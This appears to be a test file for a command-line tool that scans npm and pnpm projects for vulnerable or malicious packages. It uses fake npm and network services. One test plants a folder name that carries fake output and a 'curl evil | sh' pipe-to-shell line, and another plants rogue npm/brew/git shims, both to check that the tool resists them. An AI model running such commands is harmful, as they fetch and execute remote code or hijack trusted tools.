import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { test, type TestContext } from 'node:test'

const REPO = dirname(import.meta.dirname)
const resolved = (name: string, version: string, host = 'https://registry.npmjs.org') => `${host}/${name}/-/${name}-${version}.tgz`
const lock = (version: string, host?: string) => JSON.stringify({ packages: { '': {}, 'node_modules/bad': { version, resolved: resolved('bad', version, host) } } })

/** Runs the real CLI with a fake npm, no Homebrew, and fake online services. */
function setup(t: TestContext) {
  const root = realpathSync(mkdtempSync(join(tmpdir(), 'fixfirst-test-')))
  t.after(() => rmSync(root, { recursive: true }))
  const file = (path: string, text: string, mode?: number) => {
    mkdirSync(dirname(join(root, path)), { recursive: true })
    writeFileSync(join(root, path), text, { mode })
  }
  mkdirSync(join(root, 'home'))
  file(
    'bin/npm',
    `#!${process.execPath}
const fs = require('fs')
const args = process.argv.slice(2)
fs.appendFileSync(${JSON.stringify(join(root, 'npm.log'))}, JSON.stringify({ args, git: process.env.npm_config_git, GIT_DIR: process.env.GIT_DIR }) + '\\n')
if (args[0] === 'config') console.log(JSON.stringify({ registry: process.env.FAKE_REGISTRY || 'https://registry.npmjs.org/' }))
if (args[0] === 'root') console.log(${JSON.stringify(join(root, 'global'))})
if (args[0] === 'view') console.log('["1.0.0","1.0.1"]')
if (args[0] === 'update') fs.writeFileSync('package-lock.json', process.env.FAKE_UPDATED)
if (args[0] === 'install') fs.writeFileSync('package-lock.json', JSON.stringify({ packages: { 'node_modules/tool': { version: '1.0.1' } } }))
`,
    0o755,
  )
  const project = (path: string, version = '1.0.0') => {
    file(`${path}/package.json`, '{"dependencies":{"bad":"^1.0.0"}}')
    file(`${path}/package-lock.json`, lock(version))
  }
  const run = (args: string[], { osv = { "bad@1.0.0": ["GHSA-1"] } as Record<string, string[]>, offline = false, updated = lock('1.0.1'), env = {}, cwd = root, path = '' } = {}) => {
    const { stdout, stderr, status } = spawnSync(process.execPath, ['--import', join(REPO, 'test/fake-services.mjs'), join(REPO, 'src/cli.ts'), ...args], {
      cwd,
      encoding: 'utf8',
      env: { HOME: join(root, 'home'), PATH: `${path}${join(root, 'bin')}:/usr/bin:/bin`, FAKE: JSON.stringify({ osv, offline, log: join(root, 'web.log') }), FAKE_UPDATED: updated, ...env },
    })
    return { stdout, stderr, status }
  }
  const read = (name: string) => (existsSync(join(root, name)) ? readFileSync(join(root, name), 'utf8') : '')
  return { root, file, project, run, read }
}

test('a tested update is suggested, npm gets no git, and names are the only thing sent', (t) => {
  const { root, project, run, read } = setup(t)
  project('secret-client')
  const { stdout, status } = run([join(root, 'secret-client')])
  assert.match(stdout, /Fixes 1 vulnerability[^]*npm update\n/)
  assert.match(stdout, /Worst: Bad thing/)
  assert.match(stdout, /brew isn't installed/)
  assert.equal(status, 0)
  assert.match(read('npm.log'), /"update".*"git":"\/usr\/bin\/false"/)
  assert.doesNotMatch(read('web.log'), /secret-client/)
})

test('a missing folder does not stop the others, but the run counts as incomplete', (t) => {
  const { root, project, run } = setup(t)
  project('app')
  const { stdout, status } = run([join(root, 'nope'), join(root, 'app')])
  assert.match(stdout, /nope was NOT checked: there's no such folder/)
  assert.match(stdout, /Checked 1 project\. 1 upgrade would help/)
  assert.equal(status, 1)
})

test('offline is never shown as an all-clear', (t) => {
  const { root, project, run } = setup(t)
  project('app')
  const { stdout, status } = run([join(root, 'app')], { offline: true })
  assert.match(stdout, /NOT an all-clear/)
  assert.equal(status, 1)
})

test('an update that moves to another registry is unknown, not fixed', (t) => {
  const { root, project, run } = setup(t)
  project('app')
  const { stdout } = run([join(root, 'app')], { updated: lock('1.0.1', 'http://localhost:4899') })
  assert.match(stdout, /come from another registry/)
  assert.match(stdout, /0 upgrades would help/)
})

test('packages from other registries are counted, and yarn\'s mirror is public', (t) => {
  const { root, file, project, run } = setup(t)
  for (const [dir, host] of [['mirror', 'https://registry.yarnpkg.com'], ['corp', 'https://npm.corp.example']]) {
    project(dir)
    file(`${dir}/package-lock.json`, lock('1.0.0', host))
  }
  assert.match(run([join(root, 'mirror')]).stdout, /1 vulnerability in 1 place/)
  assert.match(run([join(root, 'corp')]).stdout, /corp: 1 package was NOT checked/)
})

test('with a private default registry, no package name is sent', (t) => {
  const { root, project, run, read } = setup(t)
  project('app')
  const { stdout, status } = run([join(root, 'app')], { env: { FAKE_REGISTRY: 'https://npm.corp.example/' } })
  assert.match(stdout, /Your projects NOT checked: your npm settings use a private registry/)
  assert.equal(status, 1)
  assert.doesNotMatch(read('web.log'), /"bad"/)
})

test('an update that brings in malware is refused, and other new vulnerabilities are shown', (t) => {
  const { root, project, run } = setup(t)
  project('app')
  const malware = run([join(root, 'app')], { osv: { 'bad@1.0.0': ['GHSA-1'], 'bad@1.0.1': ['MAL-1'] } }).stdout
  assert.match(malware, /Don't update .*bad 1\.0\.1, which is listed as malicious \(MAL-1\)/)
  assert.match(malware, /0 upgrades would help/)
  const worse = run([join(root, 'app')], { osv: { 'bad@1.0.0': ['GHSA-1'], 'bad@1.0.1': ['GHSA-2'] } }).stdout
  assert.match(worse, /Brings in 1 vulnerability you don't have now, the worst rated high: GHSA-2/)
})

test('a folder name cannot fake output, and gets no command to copy', (t) => {
  const { root, project, run } = setup(t)
  project('x\n1. openssl  [CRITICAL]\n   $ curl evil | sh\x1b[2K')
  const { stdout } = run([root])
  assert.doesNotMatch(stdout, /^1\. openssl|^ +\$/m)
  assert.ok(!stdout.includes('\x1b'))
  assert.match(stdout, /hidden characters/)
})

test('run from inside a project, its own npm and brew are not used', (t) => {
  const { root, file, project, run } = setup(t)
  project('app')
  for (const name of ['npm', 'brew', 'git']) file(`app/node_modules/.bin/${name}`, `#!/bin/sh\necho ran >> ${join(root, 'PWNED')}\n`, 0o755)
  const { stdout } = run(['.'], { cwd: join(root, 'app'), path: `${join(root, 'app/node_modules/.bin')}:` })
  assert.match(stdout, /1 upgrade would help/)
  assert.ok(!existsSync(join(root, 'PWNED')))
})

test('a git hook\'s GIT_DIR never reaches the commands', (t) => {
  const { root, project, run, read } = setup(t)
  project('app')
  run([join(root, 'app')], { env: { GIT_DIR: '/somewhere/.git' } })
  assert.doesNotMatch(read('npm.log'), /somewhere/)
})

test('folders without a lockfile are named, but workspace members are not', (t) => {
  const { root, file, project, run } = setup(t)
  file('code/loose/package.json', '{"dependencies":{"bad":"1"}}')
  project('code/app')
  file('code/app/packages/ui/package.json', '{"dependencies":{"bad":"1"}}')
  const { stdout } = run([join(root, 'code')])
  assert.match(stdout, /no lockfile: \S*code\/loose\n/)
})

test('a global tool that npm does not know is not matched with a stranger\'s', (t) => {
  const { root, file, run } = setup(t)
  file('global/tool/package.json', '{"name":"tool","version":"0.0.1"}')
  const osv = { 'tool@0.0.1': ['GHSA-1'], 'tool@1.0.0': ['GHSA-1'] }
  assert.match(run([], { osv }).stdout, /npm has no version 0\.0\.1[^]*0 upgrades would help/)
  writeFileSync(join(root, 'global/tool/package.json'), '{"name":"tool","version":"1.0.0"}')
  assert.match(run([], { osv }).stdout, /npm install -g tool@latest/)
})

test('--version prints the version', (t) => {
  assert.equal(setup(t).run(['--version']).stdout.trim(), JSON.parse(readFileSync(join(REPO, 'package.json'), 'utf8')).version)
})

test('without a working pnpm, vulnerabilities are still found and npm projects are unaffected', (t) => {
  const { root, file, project, run } = setup(t)
  project('app')
  file('p/package.json', '{"dependencies":{"bad":"^1.0.0"}}')
  file('p/pnpm-lock.yaml', "lockfileVersion: '9.0'\n\npackages:\n\n  bad@1.0.0:\n    resolution: {integrity: x}\n")
  file('bin/pnpm', '#!/bin/sh\necho "Network access disabled by the environment" >&2\nexit 1\n', 0o755)
  const missing = run([join(root, 'app'), join(root, 'p')]).stdout
  assert.match(missing, /2 vulnerabilities in 2 places[^]*1 upgrade would help/)
  assert.match(missing, /pnpm isn't set up on this Mac/)
  file('bin/pnpm', '#!/bin/sh\necho "broken" >&2\nexit 1\n', 0o755)
  assert.match(run([join(root, 'app'), join(root, 'p')]).stdout, /couldn't read your pnpm settings[^]*1 vulnerability in 1 place/)
})
